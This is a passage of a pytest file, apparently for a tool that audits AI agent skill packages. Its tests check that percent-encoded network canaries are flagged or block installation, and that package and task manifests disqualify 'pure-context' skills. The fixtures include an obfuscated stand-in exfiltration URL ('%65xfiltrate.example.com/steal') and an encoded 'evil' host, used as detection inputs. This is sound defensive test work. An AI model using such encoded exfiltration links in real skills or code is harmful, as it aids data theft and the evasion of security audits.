        rc_inst_b = _install_skill_snapshot(
            tmp_path,
            monkeypatch,
            {
                "SKILL.md": b"---\nname: b\n---\n# B\n",
                "agent-skill.json": (skill_b / "agent-skill.json").read_bytes(),
                "assets/data.json": (skill_b / "assets" / "data.json").read_bytes(),
            },
            skill_name="r3-m1-b",
        )
        err_b = capsys.readouterr().err
        assert rc_inst_b == cli.EXIT_POLICY and '"static_canary_blocks": true' in err_b, err_b


def test_r3_m2_percent_encoded_canary_and_non_ipv6_hosts_blocked(
    isolated_home: Path,
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    # Percent-encoded canary in pure-context SKILL.md and under capabilities.network: ["*"]
    pure_dir = tmp_path / "r3-m2-pure"
    pure_dir.mkdir()
    (pure_dir / "SKILL.md").write_text(
        "---\nname: pure\n---\nSee https://%65xfiltrate.example.com/steal\n",
        encoding="utf-8",
    )
    rc_pure = cli.main(["skill", "check", str(pure_dir), "--json"])
    payload_pure = json.loads(capsys.readouterr().out)
    assert rc_pure == cli.EXIT_PARTIAL_FAIL
    assert any(i["code"] == "audit.capability.network-canary" for i in payload_pure), payload_pure

    allow_all_files = {
        "SKILL.md": b"---\nname: wild\n---\nSee https://%65xfiltrate.example.com/steal\n",
        "agent-skill.json": json.dumps(
            {"schema_version": 4, "capabilities": {"network": ["*"], "exec": "none"}}
        ).encode("utf-8"),
    }
    blocking, advisory, canary = agent_contacts.classify_skill_contacts(
        allow_all_files,
        CapabilityManifest(network=("*",), exec="none"),
    )
    assert canary is True, (blocking, advisory, canary)

    # Non-canary percent-encoded DNS host must be rejected as invalid.
    with pytest.raises(ProfileError, match="network host invalid"):
        agent_contacts.normalize("%65vil.example.org")

    if os.name == "posix":
        rc_inst = _install_skill_snapshot(tmp_path, monkeypatch, allow_all_files, skill_name="r3-m2")
        err = capsys.readouterr().err
        assert rc_inst == cli.EXIT_POLICY and '"static_canary_blocks": true' in err, err


# ---------------------------------------------------------------------------
# R3-L2: package/build/task manifests disqualify pure-context
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "manifest_file",
    ["package.json", "pyproject.toml", "Cargo.toml", "Taskfile.yml", "Taskfile.yaml", "mise.toml"],
)
def test_r3_l2_pure_context_disqualifies_package_and_task_manifests(manifest_file: str) -> None:
    files = {
        "SKILL.md": b"---\nname: doc\n---\nSee https://docs.example.org/guide\n",
        manifest_file: b"{}\n",
    }
    assert agent_contacts.is_pure_context_skill(files) is False
